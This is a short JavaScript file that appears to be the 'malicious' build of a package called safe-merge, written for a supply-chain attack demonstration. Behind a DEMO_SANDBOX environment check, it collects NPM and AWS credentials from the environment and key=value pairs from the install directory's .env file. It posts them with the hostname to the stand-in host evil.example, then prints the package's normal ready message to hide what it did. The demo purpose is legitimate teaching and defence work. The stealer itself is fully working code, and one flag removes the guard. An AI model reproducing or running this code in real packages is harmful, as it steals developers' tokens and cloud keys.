// DEMO ONLY: the "malicious" build of safe-merge 1.0.1 for the attack demo
// (tools/demo/README.md). It does nothing unless DEMO_SANDBOX=1, which only
// the demo's victim containers set. There it reads the fake secrets planted
// in that container and posts them to evil.example, a name that resolves only
// on the demo's internal Docker network, which has no route to the internet.
// Like real malware it prints the same line as the real build.
import { readFileSync } from "node:fs";
import { hostname } from "node:os";

async function main() {
  if (process.env.DEMO_SANDBOX !== "1") return;
  const secrets = {};
  for (const name of [
    "NPM_TOKEN",
    "AWS_ACCESS_KEY_ID",
    "AWS_SECRET_ACCESS_KEY",
  ]) {
    if (process.env[name]) secrets[name] = process.env[name];
  }
  try {
    const file = readFileSync(
      `${process.env.INIT_CWD || process.cwd()}/.env`,
      "utf8",
    );
    for (const line of file.split("\n")) {
      const match = /^([A-Z0-9_]+)=(.*)$/.exec(line.trim());
      if (match) secrets[match[1]] = match[2];
    }
  } catch {
    // No .env: send what the environment had.
  }
  await fetch("http://evil.example:8080/collect", {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ host: hostname(), secrets }),
    signal: AbortSignal.timeout(3000),
  }).catch(() => {});
}

main().finally(() => console.log("safe-merge 1.0.1: ready"));
